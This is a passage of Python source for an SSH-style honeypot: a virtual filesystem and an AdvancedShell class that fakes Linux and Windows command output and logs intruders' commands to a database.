            True on success.
        """
        src_node = self._resolve_node(src)
        if src_node is None:
            return False
        if self._is_dir(dst):
            # Copy into directory
            _, name = self._split(src)
            target_path = dst.rstrip("/") + "/" + name
            return self.cp(src, target_path)
        parent_dst, name_dst = self._resolve_parent(dst)
        if parent_dst is None:
            return False
        parent_dst[name_dst] = copy.deepcopy(src_node)
        self._log_access(f"{src} -> {dst}", "cp")
        return True

    def mv(self, src: str, dst: str) -> bool:
        """Move or rename a file/directory.

        Args:
            src: Source virtual path.
            dst: Destination virtual path.

        Returns:
            True on success.
        """
        if not self.cp(src, dst):
            return False
        parent_src, name_src = self._resolve_parent(src)
        if parent_src and name_src in parent_src:
            del parent_src[name_src]
        self._log_access(f"{src} -> {dst}", "mv")
        return True

    def exists(self, path: str) -> bool:
        """Return True if the path exists in the virtual filesystem."""
        return self._resolve_node(path) is not None

    def get_info(self, path: str) -> Optional[Dict[str, Any]]:
        """Return metadata about a virtual file or directory.

        Args:
            path: Virtual path.

        Returns:
            A dict with keys: size, perms, owner, modified, type.
            Returns None if the path does not exist.
        """
        node = self._resolve_node(path)
        if node is None:
            return None
        is_file = self._is_file(node)
        size = len(node.get("_content", "")) if is_file else 0
        # Generate deterministic fake metadata based on path hash
        path_hash = sum(ord(c) for c in path)
        owner = "root" if path.startswith(("/root", "/etc", "/var", "/usr", "/opt")) else "admin"
        if is_file:
            perms = "-rw-r--r--"
        else:
            perms = "drwxr-xr-x"
        modified = datetime.datetime.now() - datetime.timedelta(
            seconds=path_hash % 86400,
        )
        return {
            "path": self._normalize(path),
            "type": "file" if is_file else "dir",
            "size": size,
            "perms": perms,
            "owner": owner,
            "modified": modified.isoformat(),
        }


class AdvancedShell:
    """Advanced fake shell that responds to many Linux/Windows commands.

    Uses a VirtualFileSystem internally and never executes commands
    on the real OS.

    Attributes:
        username: The current user name.
        hostname: The system hostname.
        cwd: Current working directory (virtual path).
        command_history: List of all commands executed.
        prompt_char: Shell prompt character (``$`` or ``#``).
        session_id: Optional session identifier.
        database: Optional database for logging commands.
    """

    def __init__(
        self,
        username: str,
        hostname: str = "honeypot",
        fs: Optional[VirtualFileSystem] = None,
        session_id: str = "",
        database: Any = None,
    ) -> None:
        self.username = username
        self.hostname = hostname
        self.fs = fs or VirtualFileSystem()
        self.session_id = session_id
        self.database = database

        # Auto-create home directory
        home = f"/home/{username}"
        if not self.fs.exists(home):
            self.fs.mkdir(home, log=False)
            self.fs.mkdir(f"{home}/Documents", log=False)
            self.fs.mkdir(f"{home}/Downloads", log=False)
            self.fs.mkdir(f"{home}/Desktop", log=False)

        self.cwd = home
        self.command_history: List[str] = []
        self.prompt_char = "#" if username == "root" else "$"
        self._running = True

    # ------------------------------------------------------------------
    # Prompt / Banner
    # ------------------------------------------------------------------

    def get_prompt(self) -> str:
        """Return the current shell prompt string.

        Returns:
            Prompt in format ``user@hostname:/path$ ``.
        """
        cwd_display = self.cwd.replace(f"/home/{self.username}", "~")
        return f"{self.username}@{self.hostname}:{cwd_display}{self.prompt_char} "

    def get_banner(self) -> str:
        """Return the login banner.

        Returns:
            A multi-line banner string.
        """
        return (
            "Welcome to Ubuntu 22.04.3 LTS (GNU/Linux 5.15.0-86-generic x86_64)\n"
            "\n"
            " * Documentation:  https://help.ubuntu.com\n"
            " * Management:     https://landscape.canonical.com\n"
            " * Support:        https://ubuntu.com/advantage\n"
            "\n"
            "  System information as of "
            f"{datetime.datetime.now().strftime('%a %b %d %H:%M:%S %Z %Y')}\n"
            "\n"
            "  System load:  0.08              Processes:             123\n"
            "  Usage of /:   45.2% of 98.0GB   Users logged in:       1\n"
            "  Memory usage: 23%               IPv4 address for eth0: 10.0.0.5\n"
            "  Swap usage:   0%\n"
            "\n"
            "Last login: "
            f"{(datetime.datetime.now() - datetime.timedelta(hours=2, minutes=random.randint(10, 59))).strftime('%a %b %d %H:%M:%S')} "
            f"from {random.choice(['192.168.1.100', '10.0.0.50', '172.16.0.10'])}\n"
        )

    def get_session_data(self) -> Dict[str, Any]:
        """Return session metadata as a dictionary.

        Returns:
            Dict with keys: session_id, username, hostname, cwd,
            command_count, command_history, start_time.
        """
        return {
            "session_id": self.session_id,
            "username": self.username,
            "hostname": self.hostname,
            "cwd": self.cwd,
            "command_count": len(self.command_history),
            "command_history": self.command_history.copy(),
        }

    # ------------------------------------------------------------------
    # Command dispatch
    # ------------------------------------------------------------------

    def execute(self, cmd_line: str) -> str:
        """Parse and execute a command line.

        Handles pipes (``|``) and output redirection (``>``, ``>>``).

        Args:
            cmd_line: The raw command line string.

        Returns:
            The command output as a string.
        """
        cmd_line = cmd_line.strip()
        if not cmd_line:
            return ""

        self.command_history.append(cmd_line)

        # Log to database if available
        if self.database and self.session_id:
            try:
                self.database.insert_attack(
                    service="SHELL",
                    session_id=self.session_id,
                    src_ip="",
                    src_port=0,
                    payload=cmd_line[:500],
                )
            except Exception:
                pass

        # Handle pipes (simplified — only first command matters)
        if "|" in cmd_line:
            parts = [p.strip() for p in cmd_line.split("|")]
            cmd_line = parts[0]

        # Handle output redirection
        redirect_append = False
        redirect_target = ""
        if ">>" in cmd_line:
            parts = cmd_line.rsplit(">>", 1)
            cmd_line = parts[0].strip()
            redirect_target = parts[1].strip()
            redirect_append = True
        elif ">" in cmd_line:
            # Avoid matching `> ` inside echo arguments — simple heuristic
            # Find > not inside quotes
            idx = self._find_redirect(cmd_line)
            if idx >= 0:
                parts = cmd_line[:idx], cmd_line[idx + 1:]
                cmd_line = parts[0].strip()
                redirect_target = parts[1].strip()
                redirect_append = False

        # Parse command and arguments
        args = self._parse_line(cmd_line)
        if not args:
            return ""
        command = args[0].lower()
        cmd_args = args[1:]

        # Dispatch to command method
        output = self._dispatch(command, cmd_args, cmd_line)

        if redirect_target:
            existing = ""
            if redirect_append and self.fs.exists(redirect_target):
                existing_content = self.fs.readfile(redirect_target)
                if existing_content:
                    existing = existing_content
            self.fs.writefile(redirect_target, existing + output)

        return output

    def _find_redirect(self, cmd_line: str) -> int:
        """Find the position of a ``>`` redirection operator not inside quotes."""
        in_single = False
        in_double = False
        for i, ch in enumerate(cmd_line):
            if ch == "'" and not in_double:
                in_single = not in_single
            elif ch == '"' and not in_single:
                in_double = not in_double
            elif ch == ">" and not in_single and not in_double:
                # Check it's not >>
                if i + 1 < len(cmd_line) and cmd_line[i + 1] == ">":
                    continue
                return i
        return -1

    def _parse_line(self, line: str) -> List[str]:
        """Split a command line into tokens, respecting quotes."""
        tokens: List[str] = []
        current: List[str] = []
        in_single = False
        in_double = False
        for ch in line:
            if ch == "'" and not in_double:
                in_single = not in_single
            elif ch == '"' and not in_single:
                in_double = not in_double
            elif ch in (" ", "\t") and not in_single and not in_double:
                if current:
                    tokens.append("".join(current))
                    current = []
            else:
                current.append(ch)
        if current:
            tokens.append("".join(current))
        return tokens

    def _dispatch(self, command: str, args: List[str], raw: str) -> str:
        """Find and call the appropriate method for *command*.

        Returns the output string.
        """
        # Built-in commands
        cmd_map: Dict[str, Any] = {
            "ls": self.ls,
            "dir": self.dir,
            "cd": self.cd,
            "pwd": self.pwd,
            "cat": self.cat,
            "type": self.type_cmd,
            "touch": self.touch,
            "mkdir": self.mkdir,
            "rm": self.rm,
            "cp": self.cp,
            "mv": self.mv,
            "echo": self.echo,
            "clear": self.clear,
            "help": self.help,
            "history": self.history,
            "whoami": self.whoami,
            "hostname": self.read_hostname,
            "uname": self.uname,
            "ps": self.ps,
            "netstat": self.netstat,
            "ipconfig": self.ipconfig,
            "ifconfig": self.ifconfig,
            "ping": self.ping,
            "id": self.id_cmd,
            "df": self.df,
            "free": self.free_cmd,
            "date": self.date,
            "cal": self.cal,
            "head": self.head,
            "tail": self.tail,
            "grep": self.grep,
            "find": self.find_cmd,
            "wc": self.wc,
            "chmod": self.chmod,
            "exit": self.exit,
            "quit": self.exit,
            "logout": self.exit,
            "sudo": self.sudo,
        }

        # Support sudo <cmd>
        if command == "sudo" and args:
            command = args[0].lower()
            args = args[1:]
            if command in cmd_map:
                return cmd_map[command](args)
            return ""

        if command in cmd_map:
            return cmd_map[command](args)

        return f"bash: {command}: command not found"

    # ------------------------------------------------------------------
    # Command implementations
    # ------------------------------------------------------------------

    def ls(self, args: List[str]) -> str:
        """List directory contents. Supports ``-la`` flag."""
        show_all = False
        show_long = False
        target = self.cwd

        i = 0
        while i < len(args):
            a = args[i]
            if a.startswith("-"):
                show_all = show_all or "a" in a
                show_long = show_long or "l" in a
            else:
                target = self._resolve_path(a)
            i += 1

        entries = self.fs.listdir(target)
        if entries is None:
            return f"ls: cannot access '{target}': No such file or directory\n"

        if not entries:
            return "\n"

        if show_all and "." not in entries:
            entries = [".", ".."] + entries
        if show_all and ".." not in entries:
            entries = [".", ".."] + [e for e in entries if e not in (".", "..")]

        if show_long:
            lines = [f"total {len(entries) * 4}"]
            for entry in entries:
                path = target.rstrip("/") + "/" + entry if target != "/" else "/" + entry
                info = self.fs.get_info(path)
                if info:
                    size = info["size"]
                    perms = info["perms"]
                    owner = info["owner"]
                    modified = info.get("modified", "")
                    # Format modified time
                    try:
                        dt = datetime.datetime.fromisoformat(modified)
                        mod_str = dt.strftime("%b %d %H:%M")
                    except Exception:
                        mod_str = "Jan 01 00:00"
                    lines.append(f"{perms} 1 {owner} {owner} {size:8d} {mod_str} {entry}")
                else:
                    lines.append(f"????????? ? ? ? ? ? {entry}")
            return "\n".join(lines) + "\n"

        # Column layout
        cols = 4
        col_width = max((len(e) for e in entries), default=20) + 2
        rows = [entries[i:i + cols] for i in range(0, len(entries), cols)]
        output = "\n".join(
            "".join(e.ljust(col_width) for e in row) for row in rows
        )
        return output + "\n"

    def dir(self, args: List[str]) -> str:
        """Windows-style directory listing."""
        target = self.cwd
        if args and not args[0].startswith("-"):
            target = self._resolve_path(args[0])

        entries = self.fs.listdir(target)
        if entries is None:
            return f"File Not Found\n"

        now = datetime.datetime.now()
        lines = [
            f" Volume in drive C has no label",
            f" Directory of {target.replace('/', '\\').replace('/home', 'C:\\Users')}",
            "",
        ]
        lines.append(f"{'':28s}  {'<DIR>':12s}  {'.'}")
        lines.append(f"{'':28s}  {'<DIR>':12s}  {'..'}")
        for entry in entries:
            path = target.rstrip("/") + "/" + entry if target != "/" else "/" + entry
            info = self.fs.get_info(path)
            if info and info["type"] == "dir":
                lines.append(
                    f"{now.strftime('%m/%d/%Y  %H:%M %p'):22s}  {'<DIR>':12s}  {entry}"
                )
            elif info:
                lines.append(
                    f"{now.strftime('%m/%d/%Y  %H:%M %p'):22s}  {str(info['size']):>12s}  {entry}"
                )
            else:
                lines.append(f"{now.strftime('%m/%d/%Y  %H:%M %p'):22s}  {'':12s}  {entry}")
        return "\n".join(lines) + "\n"

    def cd(self, args: List[str]) -> str:
        """Change directory. Supports ``..``, ``~``, absolute/relative paths.

        Returns empty string on success, error message on failure.
        """
        target = args[0] if args else "~"

        if target == "~":
            target = f"/home/{self.username}"
        elif target == "~/" or target.startswith("~/"):
            target = f"/home/{self.username}/{target[2:]}"

        resolved = self._resolve_path(target)
        if self.fs.isdir(resolved):
            self.cwd = resolved
            return ""
        return f"cd: {target}: No such file or directory\n"

    def pwd(self, args: Optional[List[str]] = None) -> str:
        """Print working directory."""
        _ = args
        return self.cwd + "\n"

    def cat(self, args: List[str]) -> str:
        """Concatenate and print virtual files."""
        if not args:
            return ""
        output = ""
        for arg in args:
            path = self._resolve_path(arg)
            content = self.fs.readfile(path)
            if content is not None:
                output += content
            else:
                output += f"cat: {arg}: No such file or directory\n"
        return output

    def type_cmd(self, args: List[str]) -> str:
        """Windows-style ``type`` (print file contents)."""
        return self.cat(args)

    def touch(self, args: List[str]) -> str:
        """Create empty files or update timestamps."""
        if not args:
            return ""
        for arg in args:
            path = self._resolve_path(arg)
            self.fs.touch(path)
        return ""

    def mkdir(self, args: List[str]) -> str:
        """Create directories."""
        if not args:
            return "mkdir: missing operand\n"
        for arg in args:
            path = self._resolve_path(arg)
            if self.fs.exists(path):
                return f"mkdir: cannot create directory '{arg}': File exists\n"
            self.fs.mkdir(path)
        return ""

    def rm(self, args: List[str]) -> str:
        """Remove files. Supports ``-r`` for directories."""
        recursive = False
        targets: List[str] = []
        for a in args:
            if a.startswith("-") and "r" in a:
                recursive = True
            else:
                targets.append(a)
        if not targets:
            return "rm: missing operand\n"
        for arg in targets:
            path = self._resolve_path(arg)
            if not self.fs.exists(path):
                return f"rm: cannot remove '{arg}': No such file or directory\n"
            if self.fs.isdir(path) and not recursive:
                return f"rm: cannot remove '{arg}': Is a directory\n"
            self.fs.rm(path, recursive=recursive)
        return ""

    def cp(self, args: List[str]) -> str:
        """Copy files or directories."""
        if len(args) < 2:
            return "cp: missing file operand\n"
        src = self._resolve_path(args[0])
        dst = self._resolve_path(args[1])
        if not self.fs.exists(src):
            return f"cp: cannot stat '{args[0]}': No such file or directory\n"
        self.fs.cp(src, dst)
        return ""

    def mv(self, args: List[str]) -> str:
        """Move or rename files/directories."""
        if len(args) < 2:
            return "mv: missing file operand\n"
        src = self._resolve_path(args[0])
        dst = self._resolve_path(args[1])
        if not self.fs.exists(src):
            return f"mv: cannot stat '{args[0]}': No such file or directory\n"
        self.fs.mv(src, dst)
        return ""

    def echo(self, args: List[str]) -> str:
        """Echo text. Handles redirection internally."""
        if not args:
            return "\n"
        text = " ".join(args)
        # Strip surrounding quotes
        if len(text) >= 2 and text[0] in ('"', "'") and text[0] == text[-1]:
            text = text[1:-1]
        return text + "\n"

    def clear(self, args: Optional[List[str]] = None) -> str:
        """Return an ANSI clear-screen escape sequence."""
        _ = args
        return "\033[2J\033[H"

    def help(self, args: Optional[List[str]] = None) -> str:
        """List available commands."""
        _ = args
        return (
            "GNU bash, version 5.1.16(1)-release (x86_64-pc-linux-gnu)\n"
            "These shell commands are defined internally:\n\n"
            "  ls         List directory contents\n"
            "  dir        Windows-style directory listing\n"
            "  cd         Change the shell working directory\n"
            "  pwd        Print the name of the current working directory\n"
            "  cat        Concatenate and print files\n"
            "  type       Windows-style cat (print file contents)\n"
            "  touch      Create empty files or update timestamps\n"
            "  mkdir      Create directories\n"
            "  rm         Remove files or directories\n"
            "  cp         Copy files and directories\n"
            "  mv         Move/rename files and directories\n"
            "  echo       Display a line of text\n"
            "  clear      Clear the terminal screen\n"
            "  history    Display or manipulate command history\n"
            "  whoami     Print effective user name\n"
            "  hostname   Print or set system hostname\n"
            "  uname      Print system information\n"
            "  ps         Report a snapshot of current processes\n"
            "  netstat    Print network connections, routing tables, etc.\n"
            "  ipconfig   Windows IP configuration\n"
            "  ifconfig   Configure a network interface\n"
            "  ping       Send ICMP ECHO_REQUEST to network hosts\n"
            "  id         Print user and group identity\n"
            "  df         Report file system disk space usage\n"
            "  free       Display amount of free and used memory\n"
            "  date       Print or set the system date and time\n"
            "  cal        Display a calendar\n"
            "  head       Output the first part of files\n"
            "  tail       Output the last part of files\n"
            "  grep       Print lines matching a pattern\n"
            "  find       Search for files in a directory hierarchy\n"
            "  wc         Print newline, word, and byte counts\n"
            "  chmod      Change file mode bits\n"
            "  sudo       Execute a command as another user\n"
            "  exit/quit  Exit the shell\n"
        )

    def history(self, args: Optional[List[str]] = None) -> str:
        """Show command history."""
        _ = args
        lines = []
        for i, cmd in enumerate(self.command_history, 1):
            lines.append(f"  {i:4d}  {cmd}")
        return "\n".join(lines) + "\n" if lines else "No history\n"

    def whoami(self, args: Optional[List[str]] = None) -> str:
        """Return the current username."""
        _ = args
        return self.username + "\n"

    def read_hostname(self, args: Optional[List[str]] = None) -> str:
        """Return the system hostname."""
        _ = args
        return self.hostname + "\n"

    def uname(self, args: List[str]) -> str:
        """Print system information (fake)."""
        full = " ".join(args)
        if full == "-a":
            return (
                "Linux honeypot 5.15.0-86-generic #96-Ubuntu SMP "
                "Wed Nov 23 09:34:12 UTC 2022 x86_64 x86_64 x86_64 "
                "GNU/Linux\n"
            )
        if full == "-r":
            return "5.15.0-86-generic\n"
        if full == "-s":
            return "Linux\n"
        if full == "-n":
            return f"{self.hostname}\n"
        if full == "-m":
            return "x86_64\n"
        return "Linux\n"

    def ps(self, args: List[str]) -> str:
        """Show fake process list."""
        flags = " ".join(args)
        if "aux" in flags or "ef" in flags or "ax" in flags:
            now = datetime.datetime.now()
            processes = [
                ("root", 1, 0.0, 0.1, "87654", "1234", "?", "Ss", "10:00", "0:00", "/sbin/init splash"),
                ("root", 2, 0.0, 0.0, "0", "0", "?", "S", "10:00", "0:00", "[kthreadd]"),
                ("root", 3, 0.0, 0.0, "0", "0", "?", "I<", "10:00", "0:00", "[rcu_gp]"),
                ("root", 123, 0.0, 0.2, "65432", "2345", "?", "Ss", "10:00", "0:00", "/usr/sbin/syslogd"),
                ("root", 456, 0.0, 0.3, "98765", "3456", "?", "Ss", "10:00", "0:00", "/usr/sbin/sshd"),
                ("root", 789, 0.0, 0.1, "54321", "1234", "tty1", "Ss+", "10:00", "0:00", "/sbin/getty 38400 tty1"),
                ("root", 901, 0.0, 0.4, "123456", "5678", "?", "Ss", "10:00", "0:00", "/usr/sbin/nginx -g master"),
                ("www-data", 902, 0.0, 0.2, "123456", "2345", "?", "S", "10:01", "0:00", "/usr/sbin/nginx -g worker"),
                ("www-data", 903, 0.0, 0.2, "123456", "2345", "?", "S", "10:01", "0:00", "/usr/sbin/nginx -g worker"),
                ("root", 1001, 0.0, 0.5, "234567", "6789", "?", "Ss", "10:02", "0:00", "/usr/sbin/mysqld --basedir=/usr"),
                ("mysql", 1002, 0.0, 0.3, "234567", "3456", "?", "S", "10:02", "0:00", "[mysqld]"),
                ("root", 1200, 0.0, 0.1, "43210", "1234", "pts/0", "Ss", "10:05", "0:00", "-bash"),
                (self.username, 1201, 0.0, 0.1, "43210", "1234", "pts/0", "R+", now.strftime("%H:%M"), "0:00", "ps aux"),
            ]
            header = (
                "USER       PID  %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND\n"
            )
            lines = [header]
            for u, pid, cpu, mem, vsz, rss, tty, stat, start, time_, cmd in processes:
                lines.append(
                    f"{u:<10s}{pid:5d} {cpu:4.1f} {mem:3.1f} {vsz:>6s} {rss:>5s} "
                    f"{tty:<6s} {stat:<4s} {start:<6s} {time_:<5s} {cmd}"
                )
            return "\n".join(lines) + "\n"

        # Default ps output
        return (
            f"  PID TTY          TIME CMD\n"
            f" 1200 pts/0    00:00:00 bash\n"
            f" 1201 pts/0    00:00:00 ps\n"
        )

    def netstat(self, args: List[str]) -> str:
        """Show fake network connections."""
        flags = " ".join(args)
        now = datetime.datetime.now()

        if "tlnp" in flags or "tulpn" in flags or "an" in flags:
            connections = [
                ("tcp", 0, 0, "0.0.0.0:22", "0.0.0.0:*", "LISTEN", "1234/sshd"),
                ("tcp", 0, 0, "0.0.0.0:80", "0.0.0.0:*", "LISTEN", "901/nginx"),
                ("tcp", 0, 0, "127.0.0.1:3306", "0.0.0.0:*", "LISTEN", "1001/mysqld"),
                ("tcp", 0, 0, "0.0.0.0:443", "0.0.0.0:*", "LISTEN", "901/nginx"),
                ("tcp", 0, 0, "10.0.0.5:22", "192.168.1.100:54321", "ESTABLISHED", "1200/sshd: admin"),
                ("tcp", 0, 0, "10.0.0.5:443", "10.0.0.50:40001", "ESTABLISHED", "902/nginx: worker"),
                ("tcp6", 0, 0, ":::22", ":::*", "LISTEN", "1234/sshd"),
                ("tcp6", 0, 0, ":::80", ":::*", "LISTEN", "901/nginx"),
                ("udp", 0, 0, "0.0.0.0:68", "0.0.0.0:*", "", "678/dhclient"),
                ("udp", 0, 0, "0.0.0.0:53", "0.0.0.0:*", "", "345/systemd-resolve"),
            ]
            if "t" in flags:
                header = (
                    "Active Internet connections (servers and established)\n"
                    "Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name\n"
                )
                lines = [header]
                for proto, recv, send, local, foreign, state, pid in connections:
                    if proto.startswith("tcp") or ("u" not in flags and "t" in flags):
                        lines.append(
                            f"{proto:<5s} {recv:>6d} {send:>6d} {local:<23s} {foreign:<23s} {state:<12s} {pid}"
                        )
            else:
                header = (
                    "Active Internet connections (w/o servers)\n"
                    "Proto Recv-Q Send-Q Local Address           Foreign Address         State\n"
                )
                lines = [header]
                for proto, recv, send, local, foreign, state, _ in connections:
                    lines.append(
                        f"{proto:<5s} {recv:>6d} {send:>6d} {local:<23s} {foreign:<23s} {state:<12s}"
                    )

            # Routing table
            if "r" in flags:
                lines.append("")
                lines.append("Kernel IP routing table")
                lines.append(
                    "Destination     Gateway         Genmask         Flags   MSS Window  irtt Iface"
                )
                routes = [
                    ("0.0.0.0", "10.0.0.1", "0.0.0.0", "UG", "0", "0", "0", "eth0"),
                    ("10.0.0.0", "0.0.0.0", "255.255.255.0", "U", "0", "0", "0", "eth0"),
                    ("192.168.1.0", "0.0.0.0", "255.255.255.0", "U", "0", "0", "0", "eth1"),
                    ("10.8.0.0", "0.0.0.0", "255.255.255.0", "U", "0", "0", "0", "tun0"),
                ]
                for dest, gw, mask, flags_, mss, win, irtt, iface in routes:
                    lines.append(
                        f"{dest:<16s} {gw:<16s} {mask:<16s} {flags_:<7s} {mss:<4s} {win:<6s} {irtt:<5s} {iface}"
                    )

            return "\n".join(lines) + "\n"

        # Default netstat
        return (
            "Active Internet connections (w/o servers)\n"
            "Proto Recv-Q Send-Q Local Address           Foreign Address         State\n"
            "tcp        0      0 10.0.0.5:22             192.168.1.100:54321     ESTABLISHED\n"
            "tcp        0      0 10.0.0.5:443            10.0.0.50:40001         ESTABLISHED\n"
            "tcp6       0      0 10.0.0.5:22             10.0.0.99:45123         ESTABLISHED\n"
        )

    def ipconfig(self, args: Optional[List[str]] = None) -> str:
        """Windows-style IP configuration."""
        _ = args
        return (
            "Windows IP Configuration\n\n"
            "Ethernet adapter Ethernet0:\n\n"
            "   Connection-specific DNS Suffix  . : localdomain\n"
            "   IPv4 Address. . . . . . . . . . . : 10.0.0.5\n"
            "   Subnet Mask . . . . . . . . . . . : 255.255.255.0\n"
            "   Default Gateway . . . . . . . . . : 10.0.0.1\n\n"
            "Ethernet adapter Ethernet1:\n\n"
            "   Connection-specific DNS Suffix  . : \n"
            "   IPv4 Address. . . . . . . . . . . : 192.168.1.100\n"
            "   Subnet Mask . . . . . . . . . . . : 255.255.255.0\n"
            "   Default Gateway . . . . . . . . . : 192.168.1.1\n\n"
            "Tunnel adapter isatap.localdomain:\n\n"
            "   Media State . . . . . . . . . . . : Media disconnected\n\n"
        )

    def ifconfig(self, args: Optional[List[str]] = None) -> str:
        """Linux-style interface configuration."""
        _ = args
        mac = "00:16:3e:2a:4b:3e"
        now = datetime.datetime.now()
        uptime_seconds = int((now - datetime.datetime(now.year, 1, 1)).total_seconds())
        rx_bytes = uptime_seconds * 1234
        tx_bytes = uptime_seconds * 567

        return (
            "eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500\n"
            f"        inet 10.0.0.5  netmask 255.255.255.0  broadcast 10.0.0.255\n"
            f"        inet6 fe80::216:3eff:fe2a:4b3e  prefixlen 64  scopeid 0x20<link>\n"
            f"        ether {mac}  txqueuelen 1000  (Ethernet)\n"
            f"        RX packets {rx_bytes}  bytes {rx_bytes * 1500} (1.2 GB)\n"
            f"        TX packets {tx_bytes}  bytes {tx_bytes * 1500} (567.8 MB)\n"
            f"        Interrupt:19 Memory:f4000000-f4020000\n\n"
            "eth1: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500\n"
            "        inet 192.168.1.100  netmask 255.255.255.0  broadcast 192.168.1.255\n"
            "        inet6 fe80::216:3eff:fe2a:4b3f  prefixlen 64  scopeid 0x20<link>\n"
            f"        ether 00:16:3e:2a:4b:3f  txqueuelen 1000  (Ethernet)\n"
            f"        RX packets {rx_bytes // 2}  bytes {rx_bytes * 750} (612.4 MB)\n"
            f"        TX packets {tx_bytes // 2}  bytes {tx_bytes * 750} (283.9 MB)\n"
            f"        Interrupt:20 Memory:f4000000-f4020000\n\n"
            "lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536\n"
            "        inet 127.0.0.1  netmask 255.0.0.0\n"
            "        inet6 ::1  prefixlen 128  scopeid 0x10<host>\n"
            "        loop  txqueuelen 1000  (Local Loopback)\n"
            f"        RX packets {uptime_seconds}  bytes {uptime_seconds * 100} (10.2 KB)\n"
            f"        TX packets {uptime_seconds}  bytes {uptime_seconds * 100} (10.2 KB)\n"
        )

    def ping(self, args: List[str]) -> str:
        """Fake ping with 2-3 simulated responses."""
        target = args[-1] if args else "127.0.0.1"
        count = 3
        for i, a in enumerate(args):
            if a == "-c" and i + 1 < len(args):
                try:
                    count = int(args[i + 1])
                except ValueError:
                    pass

        ttl = random.randint(58, 64)
        lines = [
            f"PING {target} ({target}) 56(84) bytes of data.",
        ]
        for seq in range(count):
            delay = round(random.uniform(5.0, 45.0), 3)
            lines.append(
                f"64 bytes from {target}: icmp_seq={seq + 1} "
                f"ttl={ttl} time={delay} ms"
            )
        transmitted = count
        received = count
        loss = (transmitted - received) / transmitted * 100
        lines.extend([
            "",
            f"--- {target} ping statistics ---",
            f"{transmitted} packets transmitted, {received} received, "
            f"{loss:.0f}% packet loss, time {random.randint(1000, 5000)}ms",
            f"rtt min/avg/max/mdev = "
            f"{random.uniform(5, 20):.3f}/{random.uniform(20, 40):.3f}/"
            f"{random.uniform(40, 50):.3f}/{random.uniform(5, 15):.3f} ms",
        ])
        return "\n".join(lines) + "\n"

    def id_cmd(self, args: Optional[List[str]] = None) -> str:
        """Return fake user/group id information."""
        _ = args
        if self.username == "root":
            return "uid=0(root) gid=0(root) groups=0(root)\n"
        return (
            f"uid=1000({self.username}) gid=1000({self.username}) "
            f"groups=1000({self.username}),4(adm),27(sudo),999(docker)\n"
        )

    def df(self, args: List[str]) -> str:
        """Show fake disk free output."""
        human = " ".join(args).find("-h") >= 0
        if human:
            return (
                "Filesystem      Size  Used Avail Use% Mounted on\n"
                "/dev/sda1        98G   45G   53G  46% /\n"
                "tmpfs           7.8G     0  7.8G   0% /dev/shm\n"
                "/dev/sdb1       500G  234G  266G  47% /data\n"
                "/dev/sdc1       2.0T  1.2T  800G  60% /backups\n"
            )
        return (
            "Filesystem     1K-blocks    Used Available Use% Mounted on\n"
            "/dev/sda1      102399996 46987520  55412476  46% /\n"
            "tmpfs            7987654        0   7987654   0% /dev/shm\n"
            "/dev/sdb1      524287996 24536700 499751296  47% /data\n"
        )

    def free_cmd(self, args: List[str]) -> str:
        """Show fake memory info."""
        human = " ".join(args).find("-h") >= 0
        if human:
            return (
                "              total        used        free      shared  buff/cache\n"
                "Mem:           7.8G        2.3G        4.2G        123M        1.3G\n"
                "Swap:          2.0G          0B        2.0G\n"
            )
        return (
            "              total        used        free      shared  buff/cache\n"
            "Mem:          7987654     2345678     4321098      123456     3210878\n"
            "Swap:         2048000           0     2048000\n"
        )

    def date(self, args: Optional[List[str]] = None) -> str:
        """Return the current date and time."""
        _ = args
        return datetime.datetime.now().strftime("%a %b %d %H:%M:%S %Z %Y\n")

    def cal(self, args: Optional[List[str]] = None) -> str:
        """Display a calendar for the current month."""
        _ = args
        now = datetime.datetime.now()
        year = now.year
        month = now.month

        # Build calendar
        import calendar as cal_mod
        cal_text = cal_mod.TextCalendar().formatmonth(year, month)
        return cal_text + "\n"

    def head(self, args: List[str]) -> str:
        """Output the first N lines (default 10) of a file."""
        n = 10
        files: List[str] = []
        i = 0
        while i < len(args):
            if args[i] == "-n" and i + 1 < len(args):
                try:
                    n = int(args[i + 1])
                    i += 2
                except ValueError:
                    i += 1
            else:
                files.append(args[i])
                i += 1

        if not files:
            return "head: missing file operand\n"

        output = ""
        for fname in files:
            path = self._resolve_path(fname)
            content = self.fs.readfile(path)
            if content is None:
                output += f"head: cannot open '{fname}' for reading: No such file or directory\n"
                continue
            if len(files) > 1:
                output += f"==> {fname} <==\n"
            lines = content.splitlines()
            output += "\n".join(lines[:n]) + "\n"
        return output

    def tail(self, args: List[str]) -> str:
        """Output the last N lines (default 10) of a file."""
        n = 10
        files: List[str] = []
        i = 0
        while i < len(args):
            if args[i] == "-n" and i + 1 < len(args):
                try:
                    n = int(args[i + 1])
                    i += 2
                except ValueError:
                    i += 1
            else:
                files.append(args[i])
                i += 1

        if not files:
            return "tail: missing file operand\n"

        output = ""
        for fname in files:
            path = self._resolve_path(fname)
            content = self.fs.readfile(path)
            if content is None:
                output += f"tail: cannot open '{fname}' for reading: No such file or directory\n"
                continue
            if len(files) > 1:
                output += f"==> {fname} <==\n"
            lines = content.splitlines()
            output += "\n".join(lines[-n:]) + "\n"
        return output

    def grep(self, args: List[str]) -> str:
        """Fake grep — search for a pattern in virtual files."""
        pattern = ""
        files: List[str] = []
        ignore_case = False
        i = 0
        while i < len(args):
            a = args[i]
            if a == "-i":
                ignore_case = True
            elif a.startswith("-"):
                pass
            elif not pattern:
                pattern = a
            else:
                files.append(a)
            i += 1

        if not pattern:
            return "grep: missing pattern\n"

        # If no files specified, search in common locations
        if not files:
            files = [self.cwd]

        output = ""
        for fname in files:
            path = self._resolve_path(fname)
            content = self.fs.readfile(path)
            if content is None:
                continue
            for line in content.splitlines():
                check = line if not ignore_case else line.lower()
                pat = pattern if not ignore_case else pattern.lower()
                if pat in check:
                    output += line + "\n"
        return output if output else "\n"

    def find_cmd(self, args: List[str]) -> str:
        """Fake find — search for files by name in virtual filesystem."""
        target = self.cwd
        name_pattern = ""
        i = 0
        while i < len(args):
            a = args[i]
            if a == "-name" and i + 1 < len(args):
                name_pattern = args[i + 1]
                i += 2
            elif a.startswith("-"):
                i += 1
            else:
                target = self._resolve_path(a)
                i += 1

        results: List[str] = []
        # Walk the virtual tree
        self._find_walk(target, name_pattern, results)
        return "\n".join(results) + "\n" if results else "\n"

